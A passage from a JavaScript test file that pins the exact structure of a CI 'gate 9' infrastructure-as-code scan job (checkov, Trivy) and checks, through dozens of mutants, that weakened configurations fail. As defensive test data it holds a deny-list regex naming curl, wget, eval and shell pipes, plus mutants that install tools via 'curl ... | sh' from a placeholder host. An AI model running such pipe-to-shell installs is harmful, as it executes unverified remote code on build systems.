    } else {
      assert.match(s, /-m build --no-isolation --wheel --sdist --outdir "\$DIST"/);
      assert.match(s, /_bundled/);
      assert.match(s, /python" -I /);
      assert.match(s, /\.venv\/bin\/python/);
      assert.ok(!/--outdir\s+"?\$REPO_ROOT\/dist/.test(s));
    }
  });
}

// ---- Task 002-27b: gate 9, IaC scan (hash-locked checkov, verified Trivy) ----------------------------
const G9_PIP = '"$RUNNER_TEMP/checkov-env/bin/python" -m pip install --require-hashes --only-binary=:all: -r';
const G9_CHECKOV = '"$RUNNER_TEMP/checkov-env/bin/checkov" -f docker/sidecar.Dockerfile -f .github/workflows/ci.yml --framework dockerfile github_actions --skip-download --compact --quiet -o cli -o json --output-file-path console,"$RUNNER_TEMP/checkov-results.json"';
// checkov drops a schema-invalid workflow without a trace and exits 0 for it: both check types must have reported checks.
const G9_JQ = `jq -e '[(if type == "array" then .[] else . end) | select((.summary.passed // 0) + (.summary.failed // 0) > 0) | .check_type] | sort == ["dockerfile","github_actions"]' "$RUNNER_TEMP/checkov-results.json"`;
const G9_TRIVY_FLAGS = '--exit-code 1 --severity HIGH,CRITICAL --skip-check-update --skip-version-check --disable-telemetry --cache-dir "$RUNNER_TEMP/trivy-cache" --config "" --ignorefile .trivyignore.yaml --quiet';
const G9_TRIVY = (dir) => `"$RUNNER_TEMP/bin/trivy" config ${G9_TRIVY_FLAGS}${dir === 'docker' ? ' --format json --output "$RUNNER_TEMP/trivy-docker.json"' : ''} ${dir}`;
// Trivy 0.76.2 with --skip-check-update loads checks from <cache>/policy/content when that path exists and then disables the embedded
// checks: the cache dir must not exist before the scans, and the docker scan JSON must show passed checks for the Dockerfile target.
const G9_TRIVY_ABSENT = 'test ! -e "$RUNNER_TEMP/trivy-cache"';
const G9_TRIVY_JQ = `jq -e '[.Results[]? | select(.Target | endswith("sidecar.Dockerfile")) | (.MisconfSummary.Successes // 0)] | add > 0' "$RUNNER_TEMP/trivy-docker.json"`;
/** The whole executable content of gate 9, run step by step: [name prefix, logical lines, step env]. Any other line, order, flag, env or step fails. */
const G9_STEPS = [
  ['Scanner config files', ['test ! -e trivy.yaml', 'test ! -e .checkov.yaml', 'test ! -e .checkov.yml', 'test ! -e "$HOME/trivy.yaml"', 'test ! -e "$HOME/.trivy"', 'test ! -e "$HOME/.checkov.yaml"', 'test ! -e "$HOME/.checkov.yml"'], undefined],
  ['Install checkov', ['python -m venv "$RUNNER_TEMP/checkov-env"', `${G9_PIP} scripts/requirements-pip.lock`, `${G9_PIP} ci/locks/checkov.lock`], undefined],
  ['checkov', [G9_CHECKOV, G9_JQ], { CKV_SKIP_PACKAGE_UPDATE_CHECK: 'true' }],
  ['Install cosign and trivy', ['bash scripts/install-cosign.sh "$RUNNER_TEMP/bin"', 'bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"'], undefined],
  ['trivy config', [G9_TRIVY_ABSENT, G9_TRIVY('docker'), G9_TRIVY_JQ, G9_TRIVY('.github/workflows')], undefined],
  // last: no repository code runs between the config-file assertions and the scans
  ['Installer end-to-end', ['node --test ts/test/ci-tools.test.mjs'], { INGUARD_TEST_NETWORK: '1' }],
];
const G9_USES = [
  { uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1', with: { 'persist-credentials': false } },
  { uses: 'actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1', with: { 'node-version': '24' } },
  { uses: 'actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0', with: { 'python-version': '3.12' } },
];
// kind sequence of the job: checkout, setup-node, setup-python, then the run steps in G9_STEPS order
const G9_KINDS = ['uses', 'uses', 'uses', ...G9_STEPS.map(() => 'run')];
const G9_FORBIDDEN_RE = /trivy-action|setup-trivy|\blatest\b|\bcurl\b|\bwget\b|\beval\b|\|\s*(?:ba|z|da)?sh\b|\|\|\s*(?:true|:)|--insecure|--skip-policy-update|--offline-scan|--soft-fail|--skip-check(?![-\w])|--skip-dirs|--skip-files|--skip-framework|--config(?![-\w])(?!\s+"")|--config-file|--external-checks|--misconfig-scanners/;
/** Structural rules of gate 9 (`iac-scan`): the checkov lock and command, the installer calls, the Trivy flags, the forbidden forms. */
function gate9Problems(yamlText) {
  const out = [];
  const job = YAML.parse(yamlText).jobs?.['iac-scan'];
  if (!job) return ['job iac-scan is missing'];
  if (job.name !== 'gate 9 - IaC scan (checkov, trivy)') out.push(`job name: ${job.name}`);
  if (job['runs-on'] !== 'ubuntu-24.04') out.push(`runs-on: ${job['runs-on']}`);
  if (job['timeout-minutes'] !== 20) out.push(`timeout-minutes: ${job['timeout-minutes']}`);
  const jobKeys = Object.keys(job).sort().join(',');
  if (jobKeys !== 'name,runs-on,steps,timeout-minutes') out.push(`job keys must be exactly name, runs-on, steps, timeout-minutes; got ${jobKeys}`);
  const steps = stepsOf(job);
  const kinds = steps.map((s) => (s.uses ? 'uses' : typeof s.run === 'string' ? 'run' : 'other'));
  if (JSON.stringify(kinds) !== JSON.stringify(G9_KINDS)) out.push(`step kinds must be ${G9_KINDS.join('/')}; got ${kinds.join('/')}`);
  const uses = steps.filter((s) => s.uses);
  G9_USES.forEach((want, i) => {
    const got = uses[i];
    const gotShape = got ? { uses: got.uses.replace(/ #.*$/, ''), with: got.with } : undefined;
    if (JSON.stringify(Object.keys(got ?? {}).sort()) !== '["uses","with"]' || JSON.stringify(gotShape) !== JSON.stringify(want)) out.push(`uses step ${i} must be exactly ${JSON.stringify(want)}; got ${JSON.stringify(got)}`);
  });
  const runs = steps.filter((s) => typeof s.run === 'string');
  G9_STEPS.forEach(([label, lines, env], i) => {
    const step = runs[i];
    if (!step) { out.push(`missing step ${label}`); return; }
    if (!(step.name ?? '').startsWith(label)) out.push(`step ${i} must be named "${label}...": ${step.name}`);
    const got = scriptLogical(step.run);
    if (JSON.stringify(got) !== JSON.stringify(lines)) out.push(`${label}: lines differ.\n got: ${JSON.stringify(got)}\n want: ${JSON.stringify(lines)}`);
    const extra = Object.keys(step).filter((k) => !['name', 'run', 'env'].includes(k));
    if (extra.length > 0) out.push(`${label}: step key ${extra.join(', ')} is not allowed`);
    if (JSON.stringify(step.env) !== JSON.stringify(env)) out.push(`${label}: env must be ${JSON.stringify(env)}, got ${JSON.stringify(step.env)}`);
  });
  for (const s of steps) {
    for (const l of linesOfScripts([s.run ?? '', ...Object.values(s.with ?? {}).map(String), s.uses ?? ''])) if (G9_FORBIDDEN_RE.test(l)) out.push(`forbidden form in gate 9: ${l}`);
  }
  for (const f of ['.trivyignore.yaml', 'ci/locks/checkov.lock', 'scripts/install-cosign.sh', 'scripts/install-trivy.sh', 'ci/tools.sha256', 'ts/test/ci-tools.test.mjs']) if (!fs.existsSync(path.join(REPO, f))) out.push(`referenced file missing: ${f}`);
  return out;
}

/** TC-E2E-01 of ci-tools.test.mjs: skipped only without INGUARD_TEST_NETWORK=1; with it, no skip, todo or only path exists. */
const E2E_OPTIONS_RE = /^\{ skip: process\.env\.INGUARD_TEST_NETWORK === '1' \? false : 'opt-in real-network test: set INGUARD_TEST_NETWORK=1[^'\n]*', timeout: 240000 \}$/;
const E2E_BODY = [
  ", () => {",
  "  const root = tmp('inguard-e2e-');",
  "  try {",
  "    const dest = path.join(root, 'dest');",
  "    fs.mkdirSync(dest);",
  "    fs.writeFileSync(path.join(dest, 'cosign'), '#!/bin/sh\\nexit 1\\n', { mode: 0o755 });",
  "    const changed = `${PINNED[TARBALL][0] === '0' ? '1' : '0'}${PINNED[TARBALL].slice(1)}`;",
  "    const digests = path.join(root, 'tools.sha256');",
  "    fs.writeFileSync(digests, TOOLS.replace(PINNED[TARBALL], changed));",
  "    const r = spawnSync('bash', [path.join(REPO, 'scripts/install-trivy.sh'), dest], {",
  "      encoding: 'utf8',",
  "      env: { ...process.env, INGUARD_TOOLS_SHA256: digests },",
  "      timeout: 200000,",
  "    });",
  "    assert.notEqual(r.status, 0);",
  "    assert.match(r.stderr, /sha256 mismatch for trivy_0\\.76\\.2_Linux-64bit\\.tar\\.gz: got bc0fc726e017/, r.stderr);",
  "    assert.ok(!fs.existsSync(path.join(dest, 'trivy')));",
  "    assert.deepEqual(fs.readdirSync(dest), ['cosign']);",
  "  } finally {",
  "    fs.rmSync(root, { recursive: true, force: true });",
  "  }",
].join('\n');
function e2eSkipProblems(src) {
  const start = src.indexOf("test('TC-E2E-01");
  if (start === -1) return ['TC-E2E-01 test not found'];
  const open = src.indexOf(', { skip:', start);
  const arrow = src.indexOf(', () => {', start);
  const bodyEnd = src.indexOf('\n});', arrow);
  if (open === -1 || arrow === -1 || bodyEnd === -1 || open > arrow) return ['TC-E2E-01 options object not found'];
  const out = [];
  const options = src.slice(open + 2, arrow);
  if (!E2E_OPTIONS_RE.test(options)) out.push(`TC-E2E-01 options must skip only on INGUARD_TEST_NETWORK !== '1': ${options.slice(0, 160)}`);
  // the body is pinned verbatim: no early return, env alias or skip path can be planted (any spelling of process.env / return fails)
  if (src.slice(arrow, bodyEnd) !== E2E_BODY) out.push('TC-E2E-01 body differs from the pinned body');
  return out;
}

test('Task 002-27b gate 9 (AC-2.1..2.4): the real job passes the structural test and the policy rules', () => {
  assert.deepEqual(gate9Problems(text), []);
  assert.deepEqual(gateProblems(text), []);
  assert.deepEqual(surfaceProblems(text), []);
  assert.deepEqual(e2eSkipProblems(fs.readFileSync(path.join(REPO, 'ts', 'test', 'ci-tools.test.mjs'), 'utf8')), []);
  assert.ok(jobs['iac-scan']);
  assert.ok(!('iac-scan-sample' in jobs) && !('sbom-npm-sample' in jobs));
  // the lock the job installs exists, is binary-only (every manifest line is a wheel) and hashed: manifest lines == hashes > 0
  const lock = fs.readFileSync(path.join(REPO, 'ci', 'locks', 'checkov.lock'), 'utf8');
  assert.ok(/^checkov==\d/m.test(lock));
  const manifest = lock.split('\n').filter((x) => /^# [0-9a-f]{64} /.test(x));
  const hashes = lock.split('\n').filter((x) => /--hash=sha256:[0-9a-f]{64}/.test(x));
  assert.ok(manifest.length > 0);
  assert.equal(manifest.length, hashes.length, 'every hash has a manifest line and vice versa');
  for (const l of manifest) assert.match(l, /\.whl$/, `non-wheel entry in checkov.lock: ${l}`);
  for (const f of ['trivy.yaml', '.checkov.yaml', '.checkov.yml']) assert.ok(!fs.existsSync(path.join(REPO, f)), `${f} must not exist`);
  // checkov schema: ci.yml must stay valid for checkov's bundled GHA schema (the only dual-match key is cancel-in-progress)
  assert.deepEqual(checkovSchemaProblems(wf), []);
  const df = fs.readFileSync(path.join(REPO, 'docker', 'sidecar.Dockerfile'), 'utf8');
  assert.match(df, /^# checkov:skip=CKV_DOCKER_7:\S.*\n^ARG PYTHON_IMAGE=/m, 'the CKV_DOCKER_7 skip carries a reason and sits directly above ARG PYTHON_IMAGE');
});

test('Task 002-27b gate 9 mutants (in memory, ci.yml): each fails for its intended reason and moves the committed surface', () => {
  const FLAGS = G9_TRIVY_FLAGS;
  const TRIVY_DOCKER = `          ${G9_TRIVY('docker')}\n`;
  const TRIVY_WF = `          ${G9_TRIVY('.github/workflows')}\n`;
  const CHK = `          ${G9_CHECKOV}\n`;
  const JQ = `          ${G9_JQ}\n`;
  const COSIGN = '          bash scripts/install-cosign.sh "$RUNNER_TEMP/bin"\n';
  const TRIVY_INSTALL = '          bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"\n';
  const NET_STEP = "      - name: Installer end-to-end test over the real network (opt-in test, set here once per run)\n        env:\n          INGUARD_TEST_NETWORK: '1'\n        run: node --test ts/test/ci-tools.test.mjs\n";
  const CHECKOUT = '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n';
  const CFG_STEP = text.slice(text.indexOf('      - name: Scanner config files'), text.indexOf('      - name: Install checkov from the hash lock'));
  const tflag = (flag) => mutate(text, TRIVY_DOCKER, TRIVY_DOCKER.replace(` ${flag}`, ''));
  const tflag2 = (flag) => mutate(text, TRIVY_WF, TRIVY_WF.replace(` ${flag}`, ''));
  const WENV = "  NPM_CONFIG_UPDATE_NOTIFIER: 'false'\n";
  const G9_AT = text.indexOf('\n  iac-scan:\n');
  const inG9 = (from, to) => text.slice(0, G9_AT) + mutate(text.slice(G9_AT), from, to);
  const wenv = (line) => mutate(text, WENV, `${WENV}${line}\n`);
  // [name, mutated text, reason, checker]; checker 'g9' = gate9Problems, 'gate' = the policy layer (gateProblems)
  const mutants = [
    ['no --skip-check-update (docker)', tflag('--skip-check-update'), /trivy config: lines differ/, 'g9'],
    ['no --skip-check-update (workflows)', tflag2('--skip-check-update'), /trivy config: lines differ/, 'g9'],
    ['no --skip-version-check', tflag('--skip-version-check'), /trivy config: lines differ/, 'g9'],
    ['no --disable-telemetry', tflag('--disable-telemetry'), /trivy config: lines differ/, 'g9'],
    ['no --cache-dir (the default cache may hold a stale or empty checks dir)', tflag('--cache-dir "$RUNNER_TEMP/trivy-cache"'), /trivy config: lines differ/, 'g9'],
    ['cache dir elsewhere', mutate(text, TRIVY_DOCKER, TRIVY_DOCKER.replace('"$RUNNER_TEMP/trivy-cache"', '"$GITHUB_WORKSPACE/docs"')), /trivy config: lines differ/, 'g9'],
    ['no --exit-code', tflag('--exit-code 1'), /trivy config: lines differ/, 'g9'],
    ['severity LOW', mutate(text, TRIVY_DOCKER, TRIVY_DOCKER.replace('HIGH,CRITICAL', 'LOW')), /trivy config: lines differ/, 'g9'],
    ['no ignorefile', tflag2('--ignorefile .trivyignore.yaml'), /trivy config: lines differ/, 'g9'],
    // Task 002-28: gate 8 holds the same absence line and the same installer lines before its image SBOM run, so these mutants edit the gate 9 job only (inG9)
    ['trivy cache-dir absence line dropped', inG9(`          ${G9_TRIVY_ABSENT}\n`, ''), /trivy config: lines differ/, 'g9'],
    ['trivy cache-dir absence made soft', inG9(`          ${G9_TRIVY_ABSENT}\n`, `          ${G9_TRIVY_ABSENT} || true\n`), /lines differ|forbidden form/, 'g9'],
    ['trivy cache-dir absence line moved after the docker scan', text.slice(0, G9_AT) + mutate(mutate(text.slice(G9_AT), `          ${G9_TRIVY_ABSENT}\n`, ''), TRIVY_DOCKER, `${TRIVY_DOCKER}          ${G9_TRIVY_ABSENT}\n`), /trivy config: lines differ/, 'g9'],
    ['$HOME/.trivy absence line dropped (Task 002-28, modules dir)', inG9('          test ! -e "$HOME/.trivy"\n', ''), /Scanner config files: lines differ/, 'g9'],
    ['trivy proof line dropped', mutate(text, `          ${G9_TRIVY_JQ}\n`, ''), /trivy config: lines differ/, 'g9'],
    ['trivy proof weakened (any result)', mutate(text, G9_TRIVY_JQ, G9_TRIVY_JQ.replace('| add > 0', '| length >= 0')), /trivy config: lines differ/, 'g9'],
    ['trivy proof weakened (Failures counts)', mutate(text, G9_TRIVY_JQ, G9_TRIVY_JQ.replace('Successes', 'Failures')), /trivy config: lines differ/, 'g9'],
    ['trivy proof reads another file', mutate(text, G9_TRIVY_JQ, G9_TRIVY_JQ.replace('trivy-docker.json"', 'other.json"')), /trivy config: lines differ/, 'g9'],
    ['trivy docker scan without the json output', mutate(text, TRIVY_DOCKER, TRIVY_DOCKER.replace(' --format json --output "$RUNNER_TEMP/trivy-docker.json"', '')), /trivy config: lines differ/, 'g9'],
    ['trivy-cache planted by an installer (mkdir policy/content)', inG9(TRIVY_INSTALL, `${TRIVY_INSTALL}          mkdir -p "$RUNNER_TEMP/trivy-cache/policy/content"\n`), /Install cosign and trivy: lines differ/, 'g9'],
    ['workflows scan dropped', mutate(text, TRIVY_WF, ''), /trivy config: lines differ/, 'g9'],
    ['trivy scan swallowed', mutate(text, TRIVY_WF, `${TRIVY_WF.trimEnd()} || true\n`), /lines differ|forbidden form/, 'g9'],
    ['trivy --skip-dirs', mutate(text, TRIVY_DOCKER, TRIVY_DOCKER.replace(' --quiet', ' --skip-dirs docker --quiet')), /lines differ|forbidden form/, 'g9'],
    ['trivy --misconfig-scanners', mutate(text, TRIVY_DOCKER, TRIVY_DOCKER.replace(' --quiet', ' --misconfig-scanners terraform --quiet')), /lines differ|forbidden form/, 'g9'],
    ['no --config "" (docker): trivy.yaml of the workspace would load', tflag('--config ""'), /trivy config: lines differ/, 'g9'],
    ['no --config "" (workflows)', tflag2('--config ""'), /trivy config: lines differ/, 'g9'],
    ['--config "" replaced by a path', mutate(text, TRIVY_WF, TRIVY_WF.replace('--config ""', '--config "$RUNNER_TEMP/none.yaml"')), /trivy config: lines differ|forbidden form/, 'g9'],
    ['trivy --config file', mutate(text, TRIVY_DOCKER, TRIVY_DOCKER.replace(' --quiet', ' --config docs/t.yaml --quiet')), /lines differ|forbidden form/, 'g9'],
    ['trivy step env TRIVY_SKIP_DIRS', mutate(text, '      - name: trivy config (HIGH, CRITICAL; no checks-bundle or database download)\n', "      - name: trivy config (HIGH, CRITICAL; no checks-bundle or database download)\n        env:\n          TRIVY_SKIP_DIRS: docker\n"), /trivy config: env must be/, 'g9'],
    ['checkov without --require-hashes', mutate(text, `${G9_PIP} ci/locks/checkov.lock`, '"$RUNNER_TEMP/checkov-env/bin/python" -m pip install --only-binary=:all: -r ci/locks/checkov.lock'), /Install checkov: lines differ/, 'g9'],
    ['checkov without --only-binary', mutate(text, `${G9_PIP} ci/locks/checkov.lock`, '"$RUNNER_TEMP/checkov-env/bin/python" -m pip install --require-hashes -r ci/locks/checkov.lock'), /Install checkov: lines differ/, 'g9'],
    ['checkov from a bare specifier', mutate(text, `${G9_PIP} ci/locks/checkov.lock`, '"$RUNNER_TEMP/checkov-env/bin/python" -m pip install checkov'), /Install checkov: lines differ/, 'g9'],
    ['checkov from another lock', mutate(text, `${G9_PIP} ci/locks/checkov.lock`, `${G9_PIP} ci/locks/pip-audit.lock`), /Install checkov: lines differ/, 'g9'],
    ['checkov without --skip-download', mutate(text, CHK, CHK.replace(' --skip-download', '')), /checkov: lines differ/, 'g9'],
    ['checkov without github_actions', mutate(text, CHK, CHK.replace('dockerfile github_actions', 'dockerfile')), /checkov: lines differ/, 'g9'],
    ['checkov skips the workflow file', mutate(text, ' -f .github/workflows/ci.yml --framework', ' --framework'), /checkov: lines differ/, 'g9'],
    ['checkov swallowed', mutate(text, CHK, `${CHK.trimEnd()} || true\n`), /lines differ|forbidden form/, 'g9'],
    ['checkov --soft-fail', mutate(text, CHK, CHK.replace(' --quiet', ' --soft-fail --quiet')), /lines differ|forbidden form/, 'g9'],
    ['checkov --skip-check', mutate(text, CHK, CHK.replace(' --quiet', ' --skip-check CKV_DOCKER_7 --quiet')), /lines differ|forbidden form/, 'g9'],
    ['checkov -o json dropped', mutate(text, CHK, CHK.replace(' -o json', '').replace('console,"$RUNNER_TEMP/checkov-results.json"', 'console')), /checkov: lines differ/, 'g9'],
    ['checkov proof line (jq) dropped', mutate(text, JQ, ''), /checkov: lines differ/, 'g9'],
    ['checkov proof line weakened (any check type)', mutate(text, JQ, JQ.replace('sort == ["dockerfile","github_actions"]', 'length > 0')), /checkov: lines differ/, 'g9'],
    ['checkov proof line reads another file', mutate(text, JQ, JQ.replace('checkov-results.json"', 'other.json"')), /checkov: lines differ/, 'g9'],
    ['checkov proof line swallowed', mutate(text, JQ, `${JQ.trimEnd()} || true\n`), /lines differ|forbidden form/, 'g9'],
    ['checkov update check env dropped', mutate(text, "        env:\n          CKV_SKIP_PACKAGE_UPDATE_CHECK: 'true'\n", ''), /checkov: env must be/, 'g9'],
    ['checkov step env CKV_SKIP_CHECK', mutate(text, "          CKV_SKIP_PACKAGE_UPDATE_CHECK: 'true'\n", "          CKV_SKIP_PACKAGE_UPDATE_CHECK: 'true'\n          CKV_SKIP_CHECK: CKV_DOCKER_7\n"), /checkov: env must be/, 'g9'],
    ['old cancel-in-progress expression restored', mutate(text, '  cancel-in-progress: true\n', "  cancel-in-progress: ${{ github.event_name == 'pull_request' }}\n"), /cancel-in-progress: must be a literal boolean/, 'gate'],
    ['cancel-in-progress as the string "true"', mutate(text, '  cancel-in-progress: true\n', "  cancel-in-progress: 'true'\n"), /cancel-in-progress: must be a literal boolean/, 'gate'],
    ['cosign installer replaced by curl | sh', inG9(COSIGN, '          curl -fsSL https://example.invalid/cosign.sh | sh\n'), /lines differ|forbidden form/, 'g9'],
    ['trivy installer replaced by curl | bash', inG9(TRIVY_INSTALL, '          curl -fsSL https://example.invalid/install.sh | bash\n'), /lines differ|forbidden form/, 'g9'],
    ['installers swapped', text.slice(0, G9_AT) + mutate(mutate(text.slice(G9_AT), COSIGN, '@@C@@'), TRIVY_INSTALL, COSIGN).replace('@@C@@', TRIVY_INSTALL), /Install cosign and trivy: lines differ/, 'g9'],
    ['network test moved back before the scans', mutate(mutate(text, NET_STEP, ''), '      - name: Install cosign and trivy', `${NET_STEP}      - name: Install cosign and trivy`), /step 3 must be named|step 4 must be named|step 5 must be named|env must be|lines differ/, 'g9'],
    ['network test opt-in removed', mutate(text, "        env:\n          INGUARD_TEST_NETWORK: '1'\n", ''), /Installer end-to-end: env must be/, 'g9'],
    ['network test opt-in set to 0', mutate(text, "INGUARD_TEST_NETWORK: '1'", "INGUARD_TEST_NETWORK: '0'"), /Installer end-to-end: env must be/, 'g9'],
    ['network test step is a no-op', mutate(text, '        run: node --test ts/test/ci-tools.test.mjs\n', '        run: "true"\n'), /Installer end-to-end: lines differ/, 'g9'],
    ['network test narrowed by a name pattern', mutate(text, 'node --test ts/test/ci-tools.test.mjs\n', 'node --test --test-name-pattern=nothing ts/test/ci-tools.test.mjs\n'), /Installer end-to-end: lines differ/, 'g9'],
    ['config-file assertion dropped', mutate(text, '          test ! -e .checkov.yml\n', ''), /Scanner config files: lines differ/, 'g9'],
    ['home config-file assertion dropped', mutate(text, '          test ! -e "$HOME/.checkov.yaml"\n', ''), /Scanner config files: lines differ/, 'g9'],
    ['config-file assertion made soft', inG9('          test ! -e trivy.yaml\n', '          test ! -e trivy.yaml || true\n'), /Scanner config files: lines differ|forbidden form/, 'g9'],
    ['checkout of another ref (O19)', inG9('          persist-credentials: false\n      - uses: actions/setup-node', '          persist-credentials: false\n          ref: 0123456789abcdef0123456789abcdef01234567\n      - uses: actions/setup-node'), /uses step 0 must be exactly/, 'g9'],
    ['config assertions before the checkout (O20b)', text.slice(0, G9_AT) + mutate(mutate(text.slice(G9_AT), CFG_STEP, ''), CHECKOUT + '      - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1', `${CFG_STEP}${CHECKOUT}      - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1`), /step kinds must be/, 'g9'],
    ['extra trailing run step', mutate(text, NET_STEP, `${NET_STEP}      - name: extra\n        run: echo done\n`), /step kinds must be|missing step|lines differ/, 'g9'],
    ['actions/cache restoring a trivy cache', mutate(text, '      - name: trivy config (HIGH', '      - uses: actions/cache@0000000000000000000000000000000000000000\n        with:\n          path: ~/.cache/trivy\n          key: k\n      - name: trivy config (HIGH'), /step kinds must be/, 'g9'],
    ['trivy-action used', mutate(text, '      - name: trivy config (HIGH', '      - uses: aquasecurity/trivy-action@0000000000000000000000000000000000000000\n      - name: trivy config (HIGH'), /step kinds must be|forbidden form/, 'g9'],
    ['setup-trivy used', mutate(text, '      - name: trivy config (HIGH', '      - uses: aquasecurity/setup-trivy@0000000000000000000000000000000000000000\n      - name: trivy config (HIGH'), /step kinds must be|forbidden form/, 'g9'],
    ['latest tag in a step', inG9(COSIGN, `${COSIGN}          echo latest\n`), /lines differ|forbidden form/, 'g9'],
    ['job-level if', mutate(text, '  iac-scan:\n    name:', "  iac-scan:\n    if: github.event_name == 'push'\n    name:"), /job keys must be exactly/, 'g9'],
    ['job-level env CKV_SKIP_CHECK', mutate(text, '    name: gate 9 - IaC scan (checkov, trivy)\n', '    name: gate 9 - IaC scan (checkov, trivy)\n    env:\n      CKV_SKIP_CHECK: CKV_DOCKER_7\n'), /job keys must be exactly/, 'g9'],
    ['step continue-on-error on checkov', mutate(text, '      - name: checkov (dockerfile, github_actions)\n', '      - name: checkov (dockerfile, github_actions)\n        continue-on-error: true\n'), /step key continue-on-error is not allowed/, 'g9'],
    ['python 3.13 (lock is cp312)', mutate(text, "          python-version: '3.12'\n      - name: Scanner", "          python-version: '3.13'\n      - name: Scanner"), /uses step 2 must be exactly/, 'g9'],
    ['job removed', mutate(text, '  iac-scan:\n    name: gate 9 - IaC scan (checkov, trivy)', '  iac-scan-renamed:\n    name: gate 9 - IaC scan (checkov, trivy)'), /job iac-scan is missing/, 'g9'],
    // the seven workflow-level variables that switch a scanner off (M-2), plus a control
    ['workflow env CKV_SKIP_CHECK', wenv('  CKV_SKIP_CHECK: CKV_DOCKER_7,CKV_GHA_2'), /workflow env must be exactly/, 'gate'],
    ['workflow env CKV_CHECK', wenv('  CKV_CHECK: CKV_DOCKER_1'), /workflow env must be exactly/, 'gate'],
    ['workflow env TRIVY_SKIP_DIRS', wenv('  TRIVY_SKIP_DIRS: docker'), /workflow env must be exactly/, 'gate'],
    ['workflow env TRIVY_MISCONFIG_SCANNERS', wenv('  TRIVY_MISCONFIG_SCANNERS: terraform'), /workflow env must be exactly/, 'gate'],
    ['workflow env TRIVY_CACHE_DIR', wenv('  TRIVY_CACHE_DIR: docs'), /workflow env must be exactly/, 'gate'],
    ['workflow env XDG_CACHE_HOME', wenv('  XDG_CACHE_HOME: docs'), /workflow env must be exactly/, 'gate'],
    ['workflow env CKV_NO_FAIL_ON_CRASH', wenv("  CKV_NO_FAIL_ON_CRASH: 'true'"), /workflow env must be exactly/, 'gate'],
    ['workflow env removed (CI)', mutate(text, "  CI: 'true'\n", ''), /workflow env must be exactly/, 'gate'],
    ['job env on another job', mutate(text, '  schemas-assets:\n    name:', '  schemas-assets:\n    env:\n      TRIVY_SKIP_DIRS: docker\n    name:'), /job env must be exactly/, 'gate'],
  ];
  const EXPECTED_MUTANTS = 79;
  assert.equal(mutants.length, EXPECTED_MUTANTS, 'the mutant table length is pinned; update it with the table');
  assert.ok(FLAGS.includes('--cache-dir'));
  for (const [name, mutated, re, checker] of mutants) {
    const problems = checker === 'gate' ? gateProblems(mutated) : gate9Problems(mutated);
    assert.ok(problems.length > 0, `mutant must fail the ${checker} check: ${name}`);
    assert.match(problems.join('\n'), re, `mutant ${name} must fail for its intended reason; got: ${problems.join(' || ').slice(0, 400)}`);
    // every mutant also moves the committed surface (an unregenerated fixture fails)
    assert.ok(surfaceProblems(mutated).length > 0, `mutant must move the committed surface: ${name}`);
  }
  // the three named by TC-UNIT-01 also fail the policy layer
  assert.ok(gateProblems(mutate(text, `${G9_PIP} ci/locks/checkov.lock`, '"$RUNNER_TEMP/checkov-env/bin/python" -m pip install --only-binary=:all: -r ci/locks/checkov.lock')).length > 0);
  assert.ok(gateProblems(inG9(COSIGN, '          curl -fsSL https://example.invalid/cosign.sh | sh\n')).length > 0);
  assert.ok(gateProblems(mutate(text, '        run: node --test ts/test/ci-tools.test.mjs\n', "        if: github.event_name == 'push'\n        run: node --test ts/test/ci-tools.test.mjs\n")).length > 0);
});

test('Task 002-27b TC-E2E-01 of ci-tools.test.mjs cannot be skipped once INGUARD_TEST_NETWORK=1 (m-3); mutants of the skip condition fail', () => {
  const src = fs.readFileSync(path.join(REPO, 'ts', 'test', 'ci-tools.test.mjs'), 'utf8');
  assert.deepEqual(e2eSkipProblems(src), []);
  const GOOD = "{ skip: process.env.INGUARD_TEST_NETWORK === '1' ? false : 'opt-in real-network test: set INGUARD_TEST_NETWORK=1 (Task 002-27b scan job sets it)', timeout: 240000 }";
  const mutants = {
    'skip keyed on CI': mutate(src, GOOD, GOOD.replace('process.env.INGUARD_TEST_NETWORK', 'process.env.CI')),
    'always skipped': mutate(src, GOOD, "{ skip: true, timeout: 240000 }"),
    'skipped when network is set': mutate(src, GOOD, GOOD.replace("=== '1' ? false :", "!== '1' ? false :")),
    'todo added': mutate(src, GOOD, GOOD.replace(' }', ', todo: true }')),
    'only added': mutate(src, GOOD, GOOD.replace(' }', ', only: true }')),
    'body skips itself': mutate(src, "  const root = tmp('inguard-e2e-');\n", "  const root = tmp('inguard-e2e-');\n  if (!process.env.HOME) t.skip();\n"),
    'body returns early via globalThis.process.env': mutate(src, "  const root = tmp('inguard-e2e-');\n", "  if (globalThis.process.env.CI) return undefined;\n  const root = tmp('inguard-e2e-');\n"),
    'body returns early via an env alias': mutate(src, "  const root = tmp('inguard-e2e-');\n", "  const e = process.env;\n  if (e.CI) return 0;\n  const root = tmp('inguard-e2e-');\n"),
    'body assertion weakened': mutate(src, '    assert.notEqual(r.status, 0);\n', '    assert.ok(true);\n'),
    'body returns early': mutate(src, "  const root = tmp('inguard-e2e-');\n", "  if (process.env.CI) return;\n  const root = tmp('inguard-e2e-');\n"),
  };
  for (const [name, mutated] of Object.entries(mutants)) assert.ok(e2eSkipProblems(mutated).length > 0, `mutant must fail: ${name}`);
  assert.equal(Object.keys(mutants).length, 10);
});

// The installers must not create or touch the Trivy cache (an empty <cache>/policy/content disables the embedded checks, r2-1).
const INSTALLER_MKDIR_OK = new Set(['mkdir -p "$work/x" "$dest"', 'mkdir -p "$dest"']);
function installerCacheProblems(src, label) {
  const out = [];
  for (const l of src.split('\n').map((x) => x.trim()).filter((x) => x !== '' && !x.startsWith('#'))) {
    if (/trivy-cache|policy\/content|\bpolicy\b|XDG_CACHE_HOME|TRIVY_CACHE_DIR|\.cache\b|RUNNER_TEMP/.test(l)) out.push(`${label}: touches a cache or runner-temp path: ${l}`);
    if (/\bmkdir\b/.test(l) && !INSTALLER_MKDIR_OK.has(l)) out.push(`${label}: unpinned mkdir: ${l}`);
  }
  return out;
}
test('Task 002-27b r2-1: the installers neither create the Trivy cache nor touch runner-temp; planted lines fail', () => {
  const trivy = fs.readFileSync(path.join(REPO, 'scripts', 'install-trivy.sh'), 'utf8');
